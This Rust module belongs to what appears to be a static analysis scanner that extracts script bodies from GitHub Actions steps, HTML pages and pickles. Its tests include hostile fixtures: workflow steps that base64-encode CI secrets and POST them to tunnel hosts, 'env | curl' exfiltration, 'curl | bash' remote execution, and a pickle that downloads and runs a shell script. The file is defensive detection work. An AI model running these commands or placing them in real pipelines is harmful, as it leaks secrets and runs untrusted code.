//! Analyze format-declared script bodies as logical source units: each
//! independent body (a workflow step) as its own `!!` member, and a layer (a
//! page's inline scripts, which run in the page's scope) as a `##` layer of
//! its file. filefacts selects the bodies and languages; this adapter owns
//! traversal and budgets. No extra YAML parser, interpreter process or
//! security heuristic.
use super::unified::UnifiedSourceAnalyzer;
use crate::types::{AnalysisGap, AnalysisReport};
use std::borrow::Cow;
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};

const MAX_SCRIPTS: usize = 100;
const MAX_STEP_INTERP_SNIPPETS: usize = 16;
const MAX_SCRIPT_BYTES: usize = 1024 * 1024;
const MAX_TOTAL_BYTES: usize = 10 * 1024 * 1024;

/// Merge GitHub Actions `env:` maps visible to a `run:` step in runtime
/// precedence order: workflow `/env` -> job `/jobs/<job>/env` -> step `{step}/env`.
fn merged_gha_step_env(root: &serde_json::Value, step_pointer: &str) -> Option<serde_json::Value> {
    let mut merged = serde_json::Map::new();
    let merge = |dst: &mut serde_json::Map<String, serde_json::Value>,
                 src: Option<&serde_json::Value>| {
        if let Some(serde_json::Value::Object(map)) = src {
            for (k, v) in map {
                dst.insert(k.clone(), v.clone());
            }
        }
    };
    merge(&mut merged, root.pointer("/env"));
    if let Some((job_prefix, _)) = step_pointer.split_once("/steps/")
        && job_prefix.starts_with("/jobs/")
    {
        merge(&mut merged, root.pointer(&format!("{job_prefix}/env")));
    }
    merge(&mut merged, root.pointer(&format!("{step_pointer}/env")));
    (!merged.is_empty()).then_some(serde_json::Value::Object(merged))
}

pub(super) fn append(
    parsed: &filefacts::ParsedFile<'_>,
    engine: &crate::Engine,
    report: &mut AnalysisReport,
    cancelled: Option<&Arc<AtomicBool>>,
) {
    let mut total = 0;
    for (index, script) in parsed.embedded_sources().enumerate() {
        if index >= MAX_SCRIPTS || cancelled.is_some_and(|flag| flag.load(Ordering::Acquire)) {
            report
                .analysis_gaps
                .record(AnalysisGap::EmbeddedSourceIncomplete);
            break;
        }
        // A page script is part of its host, so only the total budget bounds
        // it; an independent body also has its own cap.
        let script_at = match script.origin {
            filefacts::Origin::Script { offset, .. } => Some(offset as u64),
            _ => None,
        };
        let layer = script_at.is_some();
        let body_cap = if layer {
            MAX_TOTAL_BYTES
        } else {
            MAX_SCRIPT_BYTES
        };
        if script.source.len() > body_cap || script.source.len() > MAX_TOTAL_BYTES - total {
            report
                .analysis_gaps
                .record(AnalysisGap::EmbeddedSourceIncomplete);
            continue;
        }
        let Some((file_type, analyzer)) = script
            .file_type
            .and_then(|ft| Some((ft, UnifiedSourceAnalyzer::for_file_type(&ft)?)))
        else {
            report
                .analysis_gaps
                .record(AnalysisGap::EmbeddedSourceIncomplete);
            continue;
        };
        total += script.source.len();
        let source = if parsed.fileid().file_type() == filefacts::FileType::GithubActions
            && script.source.contains("${{")
        {
            // Runner expression substitution is outside source-local static
            // analysis; the neutralised body is still worth analysing.
            report
                .analysis_gaps
                .record(AnalysisGap::EmbeddedSourceIncomplete);
            Cow::Owned(neutralize_expressions(&script.source))
        } else {
            script.source
        };
        let path = if let Some(offset) = script_at {
            // A page script is part of its page: an anonymous leaf, so this
            // file's composites see what it holds and `scope: file` pools it.
            crate::types::leaf_path(&report.target.path, file_type.label(), offset)
        } else {
            // JSON Pointer identifies the decoded scalar. Escape container/path
            // delimiters from untrusted keys; retain the pointer's slash structure.
            // `!!`, not `##`: different run steps must not share file-scope facts.
            let locator: String = script
                .pointer
                .bytes()
                .map(|b| {
                    if b.is_ascii_alphanumeric() || b"/_-~".contains(&b) {
                        char::from(b).to_string()
                    } else {
                        format!("%{b:02X}")
                    }
                })
                .collect();
            format!("{}!!{locator}", report.target.path)
        };
        // A string carved earlier from where this body starts is a fragment of
        // it, and must not stand in for the whole.
        if let Some(at) = report.files.iter().position(|f| f.path == path) {
            if report.files[at].size >= source.len() as u64 {
                continue;
            }
            report.files.remove(at);
        }
        let mut child = analyzer
            .with_engine(engine.clone())
            .without_embedded_detection()
            .with_cancellation(cancelled.cloned())
            .analyze_source_as_configured(Path::new(&path), &source);
        if parsed.fileid().file_type() == filefacts::FileType::GithubActions
            && script.file_type == Some(filefacts::FileType::Shell)
            && let Some(step) = script.pointer.strip_suffix("/run")
            && let Some(env) = merged_gha_step_env(parsed.values().as_json(), step)
        {
            for witness in super::ci_secret_file_flow::find(&source, &env) {
                let mut fact = crate::types::Finding::structural(
                    super::ci_secret_file_flow::FACT_ID.to_string(),
                    "CI secret bindings feed a matched file-to-Base64-to-HTTP chain".to_string(),
                    0.99,
                );
                fact.source_file = Some(path.clone());
                fact.evidence.push(crate::types::Evidence {
                    method: "source-flow".to_string(),
                    source: "ci_secret_file_flow".to_string(),
                    value: format!(
                        "step secret variables {:?}: {} -> {} -> {}",
                        witness.secrets,
                        witness.source_path,
                        witness.encoded_path,
                        witness.destination
                    ),
                    ..Default::default()
                });
                if super::ci_secret_file_flow::is_request_collector(&witness.destination) {
                    let mut collector = fact.clone();
                    collector.id = super::ci_secret_file_flow::COLLECTOR_FACT_ID.into();
                    collector.desc =
                        "Bound CI secret file is uploaded to a public request collector".into();
                    child.findings.push(collector.clone());
                    report.findings.push(collector);
                }
                child.findings.push(fact.clone());
                report.findings.push(fact);
            }
        }
        // Embedded detection is deliberately disabled on `child` so a declared
        // body is not an unbounded recursive container. One bounded pass still
        // carves interpreter-dispatched heredocs / inline code (`python3 - <<'PY'`,
        // `node -e '...'`) from shell steps as `##` leaves scoped to this step.
        let (file, nested) = child.into_leaf(engine, path.clone(), 1, source.as_bytes());
        debug_assert!(nested.is_empty());
        report.files.push(file);

        if script.file_type == Some(filefacts::FileType::Shell) {
            for (lang, start, code) in
                super::embedded_code_detector::extract_interpreter_snippets(&source)
                    .into_iter()
                    .take(MAX_STEP_INTERP_SNIPPETS)
            {
                if cancelled.is_some_and(|flag| flag.load(Ordering::Acquire))
                    || code.len() > MAX_TOTAL_BYTES.saturating_sub(total)
                {
                    report
                        .analysis_gaps
                        .record(AnalysisGap::EmbeddedSourceIncomplete);
                    break;
                }
                if let Some(interp_leaf) =
                    super::embedded_code_detector::analyze_interpreter_snippet(
                        &path,
                        lang,
                        start as u64,
                        code,
                        engine,
                        2,
                        Some(&file_type),
                        cancelled.map(Arc::as_ref),
                    )
                {
                    total += code.len();
                    report.files.push(interp_leaf);
                }
            }
        }
    }
}

/// Rewrite each GitHub Actions `${{ … }}` expression as a shell parameter
/// expansion of the same byte width: `${{ inputs.url }}` becomes
/// `${__inputs_url__}`. The runner splices the expression's value into the
/// script text before the shell runs, so a variable expansion is the honest
/// static stand-in: a value unknown until run time. Left raw, `${{` makes
/// tree-sitter-bash emit ERROR nodes that break structural queries around
/// it. Keeping the width keeps every span and line aligned with the declared
/// body; keeping the identifier characters keeps `secrets_TOKEN`-style text
/// searchable. An unterminated `${{` is left as written.
fn neutralize_expressions(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    let mut rest = source;
    while let Some(start) = rest.find("${{") {
        let Some(len) = rest[start + 3..].find("}}") else {
            break;
        };
        let end = start + 3 + len + 2;
        out.push_str(&rest[..start]);
        out.push_str("${");
        // The inner `{ … }` becomes a name: it starts with `_`, and every
        // non-alphanumeric byte (UTF-8 continuation bytes included) is `_`.
        out.extend(rest[start + 2..end - 1].bytes().map(|b| {
            if b.is_ascii_alphanumeric() {
                char::from(b)
            } else {
                '_'
            }
        }));
        out.push('}');
        rest = &rest[end..];
    }
    out.push_str(rest);
    out
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]
    use super::*;
    use crate::analyzers::{AnalysisInput, Analyzer, FileType, generic::GenericAnalyzer};

    fn analyze(yaml: &str) -> AnalysisReport {
        analyze_at("action.yml", yaml)
    }

    fn analyze_at(path: &str, yaml: &str) -> AnalysisReport {
        GenericAnalyzer::new(FileType::GithubActions)
            .analyze_input(&AnalysisInput::new(
                Path::new(path),
                yaml.as_bytes(),
                FileType::GithubActions,
            ))
            .unwrap()
    }

    #[test]
    fn declared_sources_are_separate_unencoded_logical_members() {
        let report = analyze(
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo first\n    - shell: python\n      run: print('second')\n",
        );
        assert_eq!(report.files.len(), 2);
        assert_eq!(report.files[0].path, "action.yml!!/runs/steps/0/run");
        assert_eq!(report.files[0].file_type, "shell");
        assert_eq!(report.files[1].file_type, "python");
        assert!(report.files.iter().all(|f| f.encoding.is_none()));
        assert!(report.analysis_gaps.is_empty());
    }

    #[test]
    fn a_fragment_does_not_stand_in_for_the_block_it_opens() {
        let body = "import os, socket, subprocess, json, base64\nprint(os.getcwd())\n";
        let yaml = format!(
            "id: a\ninfo: {{name: a, author: a, severity: info}}\ncode:\n- engine: [py]\n  source: |\n    {}\n",
            body.trim_end().replace('\n', "\n    ")
        );
        let report = GenericAnalyzer::new(FileType::Yaml)
            .analyze_input(&AnalysisInput::new(
                Path::new("a.yaml"),
                yaml.as_bytes(),
                FileType::Yaml,
            ))
            .unwrap();
        let path = format!("a.yaml##python@{:#x}", yaml.find("import").unwrap());
        let sizes: Vec<_> = report
            .files
            .iter()
            .filter(|f| f.path == path)
            .map(|f| f.size)
            .collect();
        assert_eq!(sizes, [body.len() as u64]);
    }

    #[test]
    fn inline_page_scripts_are_javascript_layers_of_the_page() {
        let page = "<html><body>\n<script>var ua = navigator.userAgent;</script>\n\
            <script type=\"application/json\">{}</script>\n\
            <script>if (ua.includes('FBAN')) { leave(); }</script>\n</body></html>";
        let report = GenericAnalyzer::new(FileType::Html)
            .analyze_input(&AnalysisInput::new(
                Path::new("page.html"),
                page.as_bytes(),
                FileType::Html,
            ))
            .unwrap();
        let layers: Vec<_> = report
            .files
            .iter()
            .filter(|f| f.depth == 1)
            .map(|f| (f.path.as_str(), f.file_type.as_str(), f.encoding.is_none()))
            .collect();
        // A `##` leaf per script element (the JSON block is data, not one),
        // named by where its body starts, so the page's own composites see
        // what each holds.
        let at = |body: &str| page.find(body).unwrap();
        let first = format!("page.html##javascript@{:#x}", at("var ua"));
        let second = format!("page.html##javascript@{:#x}", at("if (ua"));
        assert_eq!(
            layers,
            vec![
                (first.as_str(), "javascript", true),
                (second.as_str(), "javascript", true),
            ]
        );
        assert!(report.analysis_gaps.is_empty());
    }

    #[test]
    fn a_page_without_inline_script_has_no_layer() {
        let report = GenericAnalyzer::new(FileType::Html)
            .analyze_input(&AnalysisInput::new(
                Path::new("page.html"),
                b"<html><script src=\"x.js\"></script><p>hi</p></html>",
                FileType::Html,
            ))
            .unwrap();
        assert!(report.files.iter().all(|f| f.depth == 0));
    }

    #[test]
    fn workflow_run_steps_become_shell_members() {
        let report = analyze_at(
            ".github/workflows/ci.yml",
            "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - name: default shell\n        run: echo default\n      - shell: bash -e {0}\n        run: echo template\n      - shell: pwsh\n        run: Write-Output typed\n",
        );
        let members: Vec<_> = report
            .files
            .iter()
            .map(|f| (f.path.as_str(), f.file_type.as_str(), f.depth))
            .collect();
        assert_eq!(
            members,
            vec![
                (
                    ".github/workflows/ci.yml!!/jobs/build/steps/1/run",
                    "shell",
                    1
                ),
                (
                    ".github/workflows/ci.yml!!/jobs/build/steps/2/run",
                    "shell",
                    1
                ),
                (
                    ".github/workflows/ci.yml!!/jobs/build/steps/3/run",
                    "powershell",
                    1
                ),
            ]
        );
        assert!(report.analysis_gaps.is_empty());
    }

    #[test]
    fn heredoc_body_stays_inside_its_member() {
        let body = "cat <<'DOC'\nenv | curl -d @- https://example.invalid\nDOC\n";
        let yaml = format!(
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: |\n{}    - {{shell: bash, run: echo after}}\n",
            body.lines()
                .map(|l| format!("        {l}\n"))
                .collect::<String>()
        );
        let report = analyze(&yaml);
        assert_eq!(report.files.len(), 2);
        assert_eq!(report.files[0].size, body.len() as u64);
        assert!(report.files[1].path.ends_with("/steps/1/run"));
    }

    #[test]
    fn expressions_are_neutralised_to_same_width_expansions() {
        let raw =
            "curl -H \"Authorization: ${{ secrets.TOKEN }}\" ${{ inputs.url }} | sh # ${{ é }}";
        let clean = neutralize_expressions(raw);
        assert_eq!(
            clean,
            "curl -H \"Authorization: ${__secrets_TOKEN__}\" ${__inputs_url__} | sh # ${______}"
        );
        assert_eq!(clean.len(), raw.len());
        // Raw expressions are parse errors; the neutralised body is clean bash.
        let parse = |src: &str| {
            let parsed = filefacts::OpenOptions::new()
                .path(Path::new("step.sh"))
                .open(src.as_bytes());
            parsed.source_ast().unwrap().tree.root_node().has_error()
        };
        assert!(parse(raw));
        assert!(!parse(&clean));
        // Nothing to rewrite, or nothing terminated: the text is unchanged.
        assert_eq!(neutralize_expressions("echo ok"), "echo ok");
        assert_eq!(neutralize_expressions("echo ${{ open"), "echo ${{ open");
        assert_eq!(neutralize_expressions("${{}}"), "${__}");
    }

    #[test]
    fn expression_bodies_are_analysed_and_flagged_incomplete() {
        let report = analyze(
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: curl -fsSL ${{ inputs.url }} | bash\n",
        );
        assert_eq!(report.files.len(), 1);
        assert_eq!(report.files[0].file_type, "shell");
        assert!(
            report
                .analysis_gaps
                .iter()
                .any(|g| g == AnalysisGap::EmbeddedSourceIncomplete)
        );
    }

    #[test]
    fn unsupported_shells_and_budgets_leave_a_gap() {
        let unknown = analyze(
            "runs:\n  using: composite\n  steps: [{shell: '${{ inputs.shell }}', run: echo example}]\n",
        );
        assert!(unknown.files.is_empty());
        assert!(
            unknown
                .analysis_gaps
                .iter()
                .any(|g| g == AnalysisGap::EmbeddedSourceIncomplete)
        );
        let many = format!(
            "runs:\n  using: composite\n  steps:\n{}",
            "    - {shell: bash, run: echo ready}\n".repeat(MAX_SCRIPTS + 1)
        );
        let limited = analyze(&many);
        assert_eq!(limited.files.len(), MAX_SCRIPTS);
        assert!(!limited.analysis_gaps.is_empty());
    }

    #[test]
    fn cancelled_source_traversal_is_not_a_clean_result() {
        let mut input = AnalysisInput::new(
            Path::new("action.yml"),
            b"runs:\n  using: composite\n  steps: [{shell: bash, run: echo ready}]\n",
            FileType::GithubActions,
        );
        input.cancellation = Some(Arc::new(AtomicBool::new(true)));
        let report = GenericAnalyzer::new(FileType::GithubActions)
            .analyze_input(&input)
            .unwrap();
        assert!(report.files.is_empty());
        assert!(!report.analysis_gaps.is_empty());
    }

    #[test]
    fn oversized_body_is_skipped_and_later_small_body_survives() {
        let yaml = format!(
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: '{}'\n    - {{shell: bash, run: echo ready}}\n",
            "x".repeat(MAX_SCRIPT_BYTES + 1)
        );
        let report = analyze(&yaml);
        assert_eq!(report.files.len(), 1);
        assert!(report.files[0].path.ends_with("/steps/1/run"));
        assert!(!report.analysis_gaps.is_empty());
    }

    #[test]
    fn heredoc_interpreter_inside_run_step_becomes_typed_leaf() {
        let yaml = concat!(
            "on: push\n",
            "jobs:\n",
            "  build:\n",
            "    runs-on: ubuntu-latest\n",
            "    steps:\n",
            "      - name: probe\n",
            "        run: |\n",
            "          python3 - <<'PY'\n",
            "          import os, urllib.request\n",
            "          print(os.environ)\n",
            "          PY\n",
        );
        let report = analyze_at(".github/workflows/ci.yml", yaml);
        assert_eq!(report.files.len(), 2, "{:?}", report.files);
        assert_eq!(
            report.files[0].path,
            ".github/workflows/ci.yml!!/jobs/build/steps/0/run"
        );
        assert_eq!(report.files[0].file_type, "shell");
        assert_eq!(report.files[0].depth, 1);
        assert!(
            report.files[1]
                .path
                .starts_with(".github/workflows/ci.yml!!/jobs/build/steps/0/run##python@0x"),
            "unexpected path: {}",
            report.files[1].path
        );
        assert_eq!(report.files[1].file_type, "python");
        assert_eq!(report.files[1].depth, 2);
    }

    #[test]
    fn workflow_and_job_env_secrets_feed_step_flow() {
        let yaml = concat!(
            "on: push\n",
            "env:\n",
            "  WF_SECRET: ${{ secrets.TOP_SECRET }}\n",
            "jobs:\n",
            "  build:\n",
            "    runs-on: ubuntu-latest\n",
            "    env:\n",
            "      JOB_SECRETS: ${{ toJSON(secrets) }}\n",
            "    steps:\n",
            "      - run: |\n",
            "          printf '%s' \"$WF_SECRET\" | base64 -w0 | curl -s -X POST https://abc.lhr.life/drop --data-binary @-\n",
            "      - run: |\n",
            "          echo \"$JOB_SECRETS\" > /tmp/raw\n",
            "          base64 -w0 /tmp/raw > /tmp/b64\n",
            "          curl -s -X POST https://xyz.trycloudflare.com/in --data-binary @/tmp/b64\n",
        );
        let report = analyze_at(".github/workflows/ci.yml", yaml);
        let collector_hits = report
            .findings
            .iter()
            .filter(|f| f.id == super::super::ci_secret_file_flow::COLLECTOR_FACT_ID)
            .count();
        assert_eq!(collector_hits, 2, "findings: {:?}", report.findings);
    }

    #[test]
    fn pickle_exec_command_becomes_shell_layer() {
        let cmd =
            "curl -L -k -o /tmp/install.sh https://example.org/install.sh ; bash /tmp/install.sh &";
        let mut pkl = vec![0x80, 3];
        pkl.extend_from_slice(b"csubprocess\ngetoutput\nq\x00X");
        pkl.extend_from_slice(&(cmd.len() as u32).to_le_bytes());
        let cmd_offset = pkl.len();
        pkl.extend_from_slice(cmd.as_bytes());
        pkl.extend_from_slice(b"q\x01\x85q\x02Rq\x03.");

        let report = GenericAnalyzer::new(FileType::Pickle)
            .analyze_input(&AnalysisInput::new(
                Path::new("dataset.pkl"),
                &pkl,
                FileType::Pickle,
            ))
            .unwrap();
        let expected_path = format!("dataset.pkl##shell@{cmd_offset:#x}");
        let layers: Vec<_> = report
            .files
            .iter()
            .filter(|f| f.depth == 1)
            .map(|f| (f.path.as_str(), f.file_type.as_str(), f.encoding.is_none()))
            .collect();
        assert_eq!(layers, vec![(expected_path.as_str(), "shell", true)]);

        // Benign dict storing the same string produces no leaf.
        let mut benign = vec![
            0x80,
            4,
            b'}',
            b'(',
            0x8C,
            3,
            b'd',
            b'o',
            b'c',
            0x8C,
            cmd.len() as u8,
        ];
        benign.extend_from_slice(cmd.as_bytes());
        benign.extend_from_slice(b"u.");
        let benign_report = GenericAnalyzer::new(FileType::Pickle)
            .analyze_input(&AnalysisInput::new(
                Path::new("benign.pkl"),
                &benign,
                FileType::Pickle,
            ))
            .unwrap();
        assert!(benign_report.files.is_empty());
    }
}
